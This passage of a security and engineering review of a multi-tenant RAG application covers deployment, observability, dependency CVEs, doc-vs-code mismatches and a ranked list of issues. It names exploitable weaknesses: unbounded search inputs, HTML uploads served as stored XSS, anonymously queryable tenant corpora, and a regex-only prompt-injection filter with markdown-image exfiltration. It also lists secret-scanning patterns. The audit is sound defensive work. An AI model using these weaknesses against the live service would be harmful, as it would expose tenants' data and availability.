- **TEST-2 (P1).** Integration tests are designed to run against the `.env` database, which the docs describe as the live one. They create persistent ADMIN/STUDENT/FACULTY users with password `pass1234` in org 1, upload documents into the live corpus, create fake jobs (storage keys that do not exist, so they fail 5 times and become FAILED), and drain pending jobs.

---

## 12. CI/CD, Docker, deployment

- **CI** (`.github/workflows/ci.yml`): ruff `check` (E, F only), a hand-picked install of runtime deps (**not** `requirements.txt`, so the two can drift), `alembic upgrade head` on PG16, 15 unit test files, frontend `npm ci && npm run build` (tsc + vite). No `pip-audit`/`npm audit`, no image build, no integration job, no coverage. **PI, P1**
- **CD:** not in the repo. Render builds `backend/Dockerfile`, and the Render "Docker Command" must be `sh scripts/render-start.sh` (`DEPLOYMENT.md:34`). Vercel serves the frontend (`frontend/vercel.json` SPA rewrite).
- **`backend/Dockerfile`:**
  - `CMD [... "--reload"]` (`Dockerfile:33`). If the Render command override is ever missing, prod runs with the reloader.
  - Runs as **root**, no `HEALTHCHECK`.
  - Installs `libreoffice`, paddle and unstructured, so the image is multi-GB.
  - `backend/.dockerignore` does **not** exclude `.env`, so a local or VPS build bakes `backend/.env` (which `tools/ingest.py` tells operators to populate) into an image layer.
  - **BR, P1**
- `render-start.sh`: `alembic upgrade head` on every boot (fine for one instance, racy for several), `create_admin.py` on every boot when `ADMIN_EMAIL` is set (resets password and role every boot), then uvicorn with 1 worker.
- `docker-compose.yml` (dev): bind mounts, Postgres and **Qdrant (no auth) published on host ports**, `qdrant/qdrant:latest` unpinned.
- `docker-compose.prod.yml`: `--workers 4` (4× rate limits, 4 ingestion workers, 4 paddle imports), `qdrant:latest` unpinned, a stale comment saying processing is "a FastAPI BackgroundTask", no TLS. **P2**
- `frontend/Dockerfile` is dev-only (`npm install`, `npm run dev`). Fine for dev.
- **Health:** `/health` (liveness), `/health/ready` (PG + Qdrant critical, storage non-fatal), `/health/storage`. **IV** (`test_observability.py`, not in CI).
- **Graceful shutdown:** the lifespan cancels the worker task (`main.py:43-51`), but an in-flight `asyncio.to_thread` ingestion keeps running until the process dies, and the job is reaped after 15 min. Open SSE streams are cut. **PI, P2**

---

## 13. Observability

- **Logging:** JSON to stdout (`observability.py:45-82`), a `RequestIdFilter` on every record. Client `X-Request-Id` is honoured up to 64 chars and echoed back. One `http_request` line per request with tenant/user (`main.py:143-151`). For SSE, `duration_ms` measures time to headers, not stream length. **IV** (`test_observability.py`, `test_security_headers.py`).
- **Domain events:** `rag_answer` (full question, chunk ids, scores, latencies, tokens), `ingestion_job_failed`, `http_retry`, `cache_error`, `usage_log_write_failed`. Worker logs carry `job_id` but no request id.
- **Metrics:** in-memory counters and 1000-sample latency rings (`core/metrics.py`). Reset on restart, per-process, global across tenants. No Prometheus or OTLP. **PI, P2**
- **Tracing:** none (no OpenTelemetry, no spans across retrieval → rerank → LLM). **M, P2**
- **Alerting:** none in the repo.
- `storage._ensure_bucket` uses `print()` rather than the logger (`storage.py:48`). **P3**

---

## 14. Security

- **SEC-1 (P1, BR, confirmed). `GET /api/v1/audit-logs` crashes once any service-key search has happened.** `AuditLogRead.user_id: int` (`schemas/audit_log.py:10`), but the column has been nullable since `f3a1b2c4d5e6`, and service-key searches write `user_id=None` (`search.py:54-61`). FastAPI response validation then raises, giving a 500, so the audit trail is unreadable from the moment the key is used.
- **SEC-2 (P1). Unbounded `SearchRequest`.** `query: str` has no max length and `top_k: int = 5` has **no bounds** (`schemas/search.py:6-9`). `top_k=10**6` produces Qdrant `limit=4e6` plus SQL `LIMIT` plus a rerank payload. Authenticated callers only, but the 60/min limit does not bound per-call cost.
- **SEC-3 (P2). Upload validation.**
  - Good: size cap (after full read, ING-9), libmagic sniff with ext/MIME pairing (`document_service.py:38-40`), storage key built from a UUID plus a sanitized extension (`:51-52`), **IV** for traversal (`test_security.py`).
  - Gaps: `.html` uploads are stored with `ContentType=text/html` and served from presigned Supabase URLs (stored-XSS on the storage origin, P3). No zip-bomb or decompression limits for docx/xlsx/pptx. Suspected XXE or entity expansion through `unstructured`'s XML/HTML parsing (lxml); admin-only, P3. `filename=None` → `os.path.splitext(None)` → 500 (P3).
- **SEC-4. SSRF:** no user-supplied URLs are fetched anywhere. All outbound hosts are fixed (Gemini, Jina, Upstash, S3 endpoint from env). **None found.**
- **SEC-5. SQL injection:** raw SQL in `claim_next`, `recover_stale_jobs`, `keyword_search` and `_discriminating_terms` is fully parameterized. `usage_service.py:79` and `eval_service.py:88` build `interval '{days} days'` with an f-string, but `days` is validated `int` 1–365 by `Query`. **No injectable path found.** Fragile pattern. P3
- **SEC-6. XSS (frontend):** `react-markdown@9` **without** `rehype-raw` (`AnswerBody.tsx:119-125`), so raw HTML is not rendered. Links get `rel="noopener noreferrer nofollow"` and react-markdown's default `urlTransform` blocks `javascript:`. No `dangerouslySetInnerHTML` anywhere in `src`. Filenames render as text. **No XSS found** (confirmed by reading). Residual risks: markdown `<img>` beacons (GEN-6) and no CSP on the Vercel frontend. P2
- **SEC-7. CORS:** `allow_origins` from env, default `"*"` (`config.py:121`, `.env.example:52`), `allow_credentials` not set (False). Because auth uses bearer tokens rather than cookies, the comment's claim that `"*"` lets any website use a logged-in session (`main.py:87-91`) is inaccurate. It is still a misconfiguration footgun. P2
- **SEC-8. Rate limiting:** see AUTH-6 (in-memory, per-process, likely keyed on the proxy IP). **P1, suspected.**
- **SEC-9. Secrets in the repo:** I pattern-scanned all tracked files and the full `git log --all -p` (Google `AIza…`, `sk-…`, `jina_…`, AWS `AKIA…`, GitHub tokens, private keys, Neon `npg_…`, `*_API_KEY=` / `*_TOKEN=` / `*_SECRET_KEY=` assignments). **No real secrets were found.** Only placeholders or examples:
  - `.env.example:12`: JWT dev placeholder
  - `OPERATIONS_RUNBOOK.md:490`: `JWT_SECRET_KEY=test` in an example command
  - `DOCUMENTATION.md:1686`: example password string
  - `dev.txt.txt` and `New Text Document.txt` are 0 bytes
  - `.claude/settings.json` holds no secrets, but it allow-lists `Bash(python -)` (arbitrary Python execution permission for agents, P3)
- **SEC-10. Sensitive logging:** full anonymous questions are logged and persisted (GEN-8). Search audit stores the first 200 chars of the query. `/health/storage` returns the raw boto exception text **unauthenticated** (`main.py:167-168`), which can include endpoint, bucket or request details (P2). The readiness endpoint correctly returns error type names only.
- **SEC-11. JWT library:** python-jose 3.3.0 is unmaintained and has known CVEs (CVE-2024-33663 algorithm confusion, CVE-2024-33664 JWE decompression DoS). Impact is limited by the pinned `algorithms=[HS256]`, but it should be migrated to PyJWT. **P1**

---

## 15. Dependencies (`backend/requirements.txt`)

- All top-level packages are pinned `==`. There is **no lockfile or hashes for transitive deps**. CI installs a separate hand-written subset (`ci.yml` "Install runtime dependencies").
- **Known-outdated or vulnerable (please verify with pip-audit):**
  - `fastapi==0.115.0` pulls `starlette<0.39`, which is exposed to CVE-2024-47874 (multipart DoS, fixed in 0.40.0). It also has the streaming dependency-teardown behaviour behind RET-6.
  - `python-multipart==0.0.12` (CVE-2024-53981, fixed in 0.0.18).
  - `python-jose==3.3.0` (SEC-11).
  - `qdrant-client==1.11.3`: `search()` is deprecated.
  - `uvicorn==0.30.6` and `unstructured==0.15.13` are old.
- **Heavy:** `paddlepaddle==2.6.2` + `paddleocr==2.8.1` (~1 GB, only used for scanned PDF pages), `unstructured[...]` + `libreoffice` in the image, `langchain-text-splitters` (one class used). On a 512 MiB Render instance this is the main OOM driver (`render-start.sh:24-31`). **UN at current scale, P2**
- **Licensing:** `PyMuPDF==1.24.10` is **AGPL-3.0**. For a hosted SaaS this has obligations, or needs a commercial licence. **P2**
- **Frontend:** caret ranges but `package-lock.json` is committed. Modern stack (React 18, react-markdown 9, Vite 5, Tailwind 4). No `npm audit` in CI.

---

## 16. Technical debt and junk

- **Junk files:**
  - `New Text Document.txt` (0 B), `dev.txt.txt` (0 B), root `package-lock.json` (empty `"CollegeRag"` lockfile)
  - committed binaries `DOCUMENTATION.pdf` (1.5 MB) and `LLM_ENGINEERING.pdf` (3.1 MB)
  - `carousel/` (marketing HTML)
  - stray `.gitkeep`s in non-empty dirs (`backend/`, `frontend/`, `docker/`, `alembic/versions/`)
- **Doc sprawl:** about 17k lines across `DOCUMENTATION.md`, `LLM_ENGINEERING.md`, `INTERVIEW_HANDBOOK.md`, `DEVELOPMENT_STRATEGY.md`, `ENGINEERING_ROADMAP.md`. `Articheture.md` (misspelled) and `Roadmap.md`/`prd.md` describe Redis, RAGAS, BM25 and semantic chunking, none of which exist as described.
- **Dead code:** `services/org_service.py` (never called), `repositories/chunk_repository.py`, `schemas/chunk.py`/`collection.py`/`organization.py`, `storage.object_exists`, `llm/openrouter_provider.py`, the image OCR branch in `extraction/router.py`, STUDENT/FACULTY roles (no capabilities).
- **Import-time side effects:** a boto3 client plus a network `head_bucket` at import (`storage.py:18-55`), and a Qdrant client at import (`vector_store.py:13-16`). These make the app hard to test and slow to boot.
- **Synchronous design:** all endpoints are sync and use blocking httpx in the threadpool (40 threads by default). Long LLM calls bound concurrency.
- Inline comments are extremely long. Ruff format is deliberately not applied (`ci.yml` comment).

---

## 17. Doc claims vs code (spot checks)

| Claim | Reality |
|---|---|
| README: service key "accepted only on `POST /api/v1/search`" | **False.** Also accepted on document list/get/text and `/metrics` (AUTH-5). |
| README diagram: `tools/ingest.py` → Postgres job queue | **False.** `ingest_file` calls `index_document` directly (`tools/ingest.py:191`). |
| README: "Multi-tenant ... own Qdrant collection" | True for storage. All chat corpora are publicly queryable (ISO-1). |
| PRODUCTION_REVIEW P0-1: destructive re-index | **Fixed** (upsert-then-prune), but orphan vectors remain (ING-6). |
| `docker-compose.prod.yml`: processing is a BackgroundTask; `/ask` 20/min | **Stale.** It is the Postgres queue; there is no `/ask`; chat is 120/min. |
| `Articheture.md`/`Roadmap.md`: Redis, RAGAS, BM25, semantic chunking | Redis is only an optional Upstash REST embedding cache. No RAGAS, no BM25 (`ts_rank` plus a DF filter), fixed-size chunking. |
| CI comment: excluded tests need Qdrant or storage | `test_reranker.py` is pure unit and `test_document_read_api.py` needs only PG, yet both are excluded. |
| `audit_service` docstring: audit row failure fails the request | True (same session) for writes. Reads are broken by SEC-1. |

---

## 18. Running the backend tests locally

- **Python:** 3.12 (`backend/Dockerfile:1`, `ci.yml` `python-version: "3.12"`).
- **Fast tier (what CI runs; no live services):**
  ```bash
  cd backend
  python3.12 -m venv .venv && . .venv/bin/activate
  pip install fastapi==0.115.0 uvicorn==0.30.6 sqlalchemy==2.0.35 alembic==1.13.3 \
    psycopg2-binary==2.9.9 pydantic-settings==2.5.2 bcrypt==4.2.0 \
    "python-jose[cryptography]==3.3.0" email-validator==2.2.0 boto3==1.43.53 \
    python-multipart==0.0.12 langchain-text-splitters==0.3.0 qdrant-client==1.11.3 \
    slowapi==0.1.9 pytest==8.3.3 httpx==0.28.1
  export DATABASE_URL=postgresql+psycopg2://u:p@localhost:5432/db   # parsed only; engine is lazy
  export JWT_SECRET_KEY=test STORAGE_ENDPOINT=http://localhost:9000 STORAGE_REGION=us-east-1 \
         STORAGE_ACCESS_KEY=x STORAGE_SECRET_KEY=x
  pytest -q tests/test_cache.py tests/test_retry.py tests/test_gemini_provider.py \
    tests/test_gemini_streaming.py tests/test_rag_citations.py tests/test_rag_streaming.py \
    tests/test_chat_org_routing.py tests/test_chat_stream_sse.py tests/test_audit_service.py \
    tests/test_ingestion_queue.py tests/test_document_processing_idempotency.py \
    tests/test_usage_service.py tests/test_service_api_key.py tests/test_redis_usage_boundary.py \
    tests/test_eval_service.py tests/test_reranker.py
  ```
  - Required by `Settings`: `JWT_SECRET_KEY`, `STORAGE_ENDPOINT`, `STORAGE_REGION`, `STORAGE_ACCESS_KEY`, `STORAGE_SECRET_KEY`, plus `DATABASE_URL` or `POSTGRES_*`.
  - `conftest.py` stubs cv2, numpy, fitz, paddleocr and unstructured. `test_reranker.py` is safe to add.
  - Optional: `ruff==0.14.5`, then `ruff check .`.
- **Full suite (integration):** run `docker compose -f docker/docker-compose.yml --env-file .env exec backend python -m pytest tests/ -v` (from README) against a **disposable** database. It needs:
  - migrated Postgres with org 1
  - reachable Qdrant
  - a reachable S3-compatible bucket (otherwise importing `app.main` stalls in boto retries)
  - `DATABASE_URL` exported explicitly, or `test_document_read_api.py` skips
  - Expect `test_cross_tenant_document_access_is_impossible` to fail (no org 999) and `test_admin_only_endpoints_allow_an_admin[/api/v1/audit-logs]` to fail with a 500 after the service-key audit test (SEC-1).
  - **Do not point it at production** (TEST-2).

---

## 19. Top 15 issues, ranked

1. **P0. ISO-1: every tenant's corpus is anonymously queryable** via `/api/v1/chat[/stream]/{org_slug}`. There is no private-corpus option, and slugs are enumerable (`chat.py:32-47,140-161`). Confirmed; intentional in the comments, but incompatible with multi-tenant use.
2. **P0. RET-5: `ensure_collection` deletes an org's entire Qdrant collection on embedding-dimension mismatch**, triggered by any anonymous chat (`vector_store.py:53-56`, `retrieval_service.py:43`). Silent data loss, then every question is refused. Confirmed.
3. **P1. ING-6: orphan or duplicate vectors are served.** A Qdrant upsert is not rolled back when the Postgres transaction fails, and `semantic_search` trusts payload text without checking Postgres (`document_processing_service.py:98-126`, `retrieval_service.py:52-61`). Confirmed.
4. **P1. ING-8 / DB-1: no delete or re-index API.** The only deletion path (`tools/ingest.py --forget`) deletes vectors and blob first, then fails on FK constraints (`ingestion_jobs`/`usage_logs` → `documents`, no cascade), leaving a half-deleted document. Confirmed for API-uploaded docs.
5. **P1. SEC-1: `GET /audit-logs` returns 500** after any service-key search (`schemas/audit_log.py:10`, `user_id: int` vs a nullable column). Confirmed.
6. **P1. ING-9: upload reads the whole body into memory** before the size check (`documents.py:57`) on a 512 MiB instance. OOM DoS that takes chat down too.
7. **P1. RET-6 + `database.py:6`:** the request DB session is reused after teardown inside `StreamingResponse` (FastAPI 0.115), and there is no `pool_pre_ping` against Neon. Likely connection leaks or stale-connection 500s. Suspected; needs a runtime check.
8. **P1. AUTH-6 / SEC-8: rate limits are probably keyed on the proxy IP on Render** (no `--proxy-headers`/`FORWARDED_ALLOW_IPS`) and are in-memory per process. One global 5/min login bucket would let anyone lock admins out. Suspected.
9. **P1. RET-4 / SEC-2: unbounded cost inputs.** `/search` `top_k` and `query` have no bounds (`schemas/search.py:6-9`). Anonymous chat folds up to about 52 KB of history into the retrieval query (`rag_service.py:230-233`), driving embedding, per-term SQL count subqueries and the reranker.
10. **P1. TEST-1 / TEST-2: retrieval, fusion, prompt and ingestion are untested.** CI runs only stubs. Integration tests are broken (FK on org 999, sequential "concurrency" test) and write admin users with known passwords, documents and jobs into whatever DB `.env` targets.
11. **P1. AUTH-2 / SEC-11: JWT hardening.** No secret strength check (the `.env.example` placeholder would boot fine), no revocation or `is_active`, and unmaintained python-jose 3.3.0 with CVEs.
12. **P1. Deployment image:** `CMD ... --reload` (`backend/Dockerfile:33`), root user, no HEALTHCHECK, `.env` not excluded from the build context. CI has no dependency audit (starlette CVE-2024-47874 via FastAPI 0.115.0, python-multipart 0.0.12 CVE-2024-53981).
13. **P1. Section 10: no evaluation dataset or harness.** Zero golden questions, no retrieval or faithfulness metrics, no regression gate. Only label-free trace stats.
14. **P2. GEN-6 / SEC-6: prompt-injection defence is a 5-regex blocklist** with no structural delimiting of retrieved context. Markdown images are allowed in the UI (exfiltration channel), and there is no CSP.
15. **P2. ING-4 / ING-7:** sequential per-chunk embedding with no batching and no `taskType`. The whole embed loop runs inside one DB transaction, and with no heartbeat the 15-min lease allows double-processing under multiple workers (`docker-compose.prod.yml --workers 4`).

Also worth fixing: DB-2 (seed slug `default` vs chat `sitare`, so fresh deploys 404), ISO-2 (cross-tenant `/metrics`), `/health/storage` leaking exception text, PyMuPDF AGPL licensing, PII retention of questions, and junk and stale docs.
